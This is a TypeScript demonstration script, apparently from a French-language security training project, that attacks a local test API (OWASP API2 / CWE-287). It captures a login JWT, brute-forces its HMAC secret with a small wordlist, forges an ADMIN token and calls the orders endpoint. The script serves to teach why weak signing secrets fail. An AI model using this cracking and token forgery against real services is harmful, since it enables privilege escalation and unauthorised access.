// scripts/attacks/02-brute-force.ts
// Scénario 2 — Brute-Force du secret JWT (OWASP API2 / CWE-287)
// Démontre la rapidité de compromission d'un secret faible

import crypto from 'crypto';

const API_BASE = process.env['API_BASE'] ?? 'http://localhost:3000';

// Dictionnaire de secrets faibles (simulation d'un vrai wordlist)
const WORDLIST = [
  'password', '123456', 'secret', 'admin', 'jwt', 'token',
  'mypassword', 'supersecret', 'jwtkey', 'mysecret', 'pass123',
  'secret123', 'password123', 'letmein', 'qwerty', 'abc123',
];

function hmacSHA256(data: string, key: string): string {
  return crypto.createHmac('sha256', key).update(data).digest('base64url');
}

function trySecret(token: string, candidate: string): boolean {
  const [header, payload, signature] = token.split('.');
  if (!header || !payload || !signature) return false;
  const computed = hmacSHA256(`${header}.${payload}`, candidate);
  try {
    return crypto.timingSafeEqual(
      Buffer.from(computed, 'utf8'),
      Buffer.from(signature, 'utf8')
    );
  } catch {
    return false;
  }
}

async function attackBruteForce(): Promise<void> {
  console.log('\n=== SCÉNARIO 2 : Brute-Force du Secret JWT ===\n');

  // Étape 1 : obtenir un token légitime (simulation de capture réseau)
  const loginRes = await fetch(`${API_BASE}/auth/login`, {
    method:  'POST',
    headers: { 'Content-Type': 'application/json' },
    body:    JSON.stringify({ email: 'alice@example.com', password: 'password123' }),
  });
  const body = await loginRes.json() as { access_token?: string; message?: string };
  if (!body.access_token) {
    console.log('[1] ✅  Mode sécurisé détecté : le token n\'est pas exposé dans le body JSON.');
    console.log('    Stockage dans un cookie httpOnly — inaccessible depuis JavaScript (XSS-safe).');
    console.log('\n✅  Attaque sans objet — aucun token à brute-forcer côté client.');
    return;
  }
  const token = body.access_token;
  console.log('[1] Token capturé :', token.substring(0, 50) + '...');

  // Étape 2 : brute-force sur le wordlist
  console.log(`\n[2] Test de ${WORDLIST.length} secrets candidats...`);
  const startTime = Date.now();
  let found: string | null = null;

  for (const candidate of WORDLIST) {
    if (trySecret(token, candidate)) {
      found = candidate;
      break;
    }
  }

  const elapsed = Date.now() - startTime;

  if (found) {
    console.log(`\n❌  SECRET TROUVÉ : "${found}" en ${elapsed} ms`);
    console.log('\n[3] Fabrication d\'un token avec élévation de privilèges...');

    const [hdr, pld] = token.split('.');
    const payload = JSON.parse(Buffer.from(pld ?? '', 'base64url').toString()) as Record<string, unknown>;
    const newPayload = Buffer.from(JSON.stringify({
      ...payload, role: 'ADMIN', sub: 999,
    })).toString('base64url');

    const newSig   = hmacSHA256(`${hdr}.${newPayload}`, found);
    const newToken = `${hdr}.${newPayload}.${newSig}`;

    const res = await fetch(`${API_BASE}/orders`, {
      headers: { Authorization: `Bearer ${newToken}` },
    });
    console.log(`[4] Accès avec token forgé HTTP ${res.status} :`, await res.json());
  } else {
    console.log(`\n✅  Secret non trouvé dans le wordlist (${elapsed} ms)`);
    console.log('    (Un vrai attaquant utiliserait hashcat — 7.7 milliards h/s)');
  }

  console.log('\nAnalyse : H = 6 × log₂(62) = 35.73 bits < 128 bits (NIST)');
  console.log('Temps exhaustif GPU : K/N = 62⁶ / 7.7×10⁹ ≈ 7.4 secondes');
}

attackBruteForce().catch(console.error);
